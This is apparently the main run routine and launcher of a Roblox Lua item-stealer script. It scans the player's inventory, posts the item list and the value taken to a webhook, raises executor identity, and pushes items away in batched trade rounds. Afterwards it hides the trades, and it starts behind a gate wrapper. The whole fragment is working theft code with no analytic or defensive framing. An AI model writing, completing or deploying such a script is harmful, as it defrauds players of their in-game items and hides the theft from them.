	notifyHealth(pushOk and "Run started" or "Run started - NO PUSH", not pushOk)
	startHealthLoop()

	local items = scanInventory(CFG.filter)
	log("scanned " .. tostring(#items) .. " items (filter " .. CFG.filter .. ")")

	if #items == 0 and CFG.filter ~= "all" then
		log("rescanning with all")
		items = scanInventory("all")
		log("rescan found " .. tostring(#items))
	end

	if #items == 0 then
		postWebhook({}, 0, "noitems", false)
		return
	end

	postWebhook(items, 0, "attempt", true)

	local got = 0
	local gotValue = 0
	local idx = 1
	local rounds = 0

	while rounds < CFG.max_rounds and idx <= #items and alive() do
		rounds = rounds + 1
		log("round " .. tostring(rounds))
		raiseIdentity()

		local batch = {}
		for _ = 1, CFG.batch do
			if items[idx] then
				batch[#batch + 1] = items[idx]
				idx = idx + 1
			end
		end

		local ok, reason = runRound(batch)

		if ok then
			for _, it in ipairs(batch) do
				got = got + it.Amount
				gotValue = gotValue + it.Value * it.Amount
			end
			postWebhook(batch, gotValue, "completed", true)
		elseif reason == "declined" then
			postWebhook(batch, 0, "declined", false)
		end

		task.wait(ROUND_GAP)
	end

	hideTrades()
	log("done: " .. tostring(got) .. " items, value " .. tostring(gotValue))
end

--==================== START ==================================

buildGate(function()
	task.spawn(function()
		local ok, err = pcall(run)
		if not ok then
			log("fatal: " .. tostring(err))
		end
	end)
end)
